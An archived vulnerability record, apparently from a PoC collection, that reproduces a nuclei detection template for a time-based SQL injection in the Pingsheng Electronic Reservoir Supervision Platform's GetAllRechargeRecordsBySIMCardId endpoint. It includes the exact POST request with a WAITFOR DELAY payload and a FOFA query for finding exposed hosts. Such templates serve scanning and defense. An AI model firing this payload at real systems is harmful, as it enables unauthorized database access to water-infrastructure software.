---
title: 'pingsheng-electronic-sqli: Pingsheng Electronic Reservoir Supervision Platform - Sql Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Pingsheng Electronic Reservoir Supervision Platform
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pingsheng-electronic-sqli.yaml
biupoc_url: https://poc.biu.life/ti/rNowBqQovde5J4p5UOauo7FsadaFkzeghcHk_SMeNC9R99tEO1OaAq-EXVOKBoJE8jMJaBKrWR3Jww_HwO0PBSbvCMVs32VkRcsw4d3RQoVCUkSnMtH1gHDwveF35HVWg03e-ps
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://github.com/zan8in/pxplan/blob/main/goby_pocs/10-13-crack/redteam_20230316121609/CVD-2022-5560.go
---

# pingsheng-electronic-sqli: Pingsheng Electronic Reservoir Supervision Platform - Sql Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rNowBqQovde5J4p5UOauo7FsadaFkzeghcHk_SMeNC9R99tEO1OaAq-EXVOKBoJE8jMJaBKrWR3Jww_HwO0PBSbvCMVs32VkRcsw4d3RQoVCUkSnMtH1gHDwveF35HVWg03e-ps) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Pingsheng Electronic Reservoir Supervision Platform
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the GetAllRechargeRecordsBySIMCardId interface of Pingsheng Electronics Reservoir Supervision Platform. An attacker can access the data in the database without authorization, thereby stealing user data and leaking user information.

## PoC

```yaml
id: pingsheng-electronic-sqli

info:
  name: Pingsheng Electronic Reservoir Supervision Platform - Sql Injection
  author: s4e-io
  severity: high
  description: |
    There is a SQL injection vulnerability in the GetAllRechargeRecordsBySIMCardId interface of Pingsheng Electronics Reservoir Supervision Platform. An attacker can access the data in the database without authorization, thereby stealing user data and leaking user information.
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%B9%B3%E5%8D%87%E7%94%B5%E5%AD%90%E6%B0%B4%E5%BA%93%E7%9B%91%E7%AE%A1%E5%B9%B3%E5%8F%B0GetAllRechargeRecordsBySIMCardId%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
    - https://github.com/zan8in/pxplan/blob/main/goby_pocs/10-13-crack/redteam_20230316121609/CVD-2022-5560.go
  classification:
    cwe-id: CWE-89
  metadata:
    verified: "true"
    max-request: 1
    fofa-query: "js/PSExtend.js"
  tags: time-based-sqli,sqli,pingsheng,vuln

http:
  - raw:
      - |
        @timeout: 20s
        POST /WebServices/SIMMaintainService.asmx/GetAllRechargeRecordsBySIMCardId HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        loginIdentifer=&simcardId=';WAITFOR DELAY '0:0:6'--

    matchers:
      - type: dsl
        dsl:
          - "duration>=6"
          - 'contains_all(body,"Result","false","Message")'
          - 'contains(content_type,"text/xml")'
          - "status_code == 200"
        condition: and
# digest: 4a0a00473045022009d6704b4ca30bd7d79ab90cd8bd6eb9fe06a25ec057cdf57a0ff4a8340539e7022100d98ffe01eb62f3197bd852576d0777a85db44f95af4582777b9e55ceecd15562:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pingsheng-electronic-sqli-pingsheng-electronic-reservoir-supervision-platform-sql-injectio.yaml`](../../pocs/2025/2025_pingsheng-electronic-sqli-pingsheng-electronic-reservoir-supervision-platform-sql-injectio.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pingsheng-electronic-sqli.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://github.com/zan8in/pxplan/blob/main/goby_pocs/10-13-crack/redteam_20230316121609/CVD-2022-5560.go
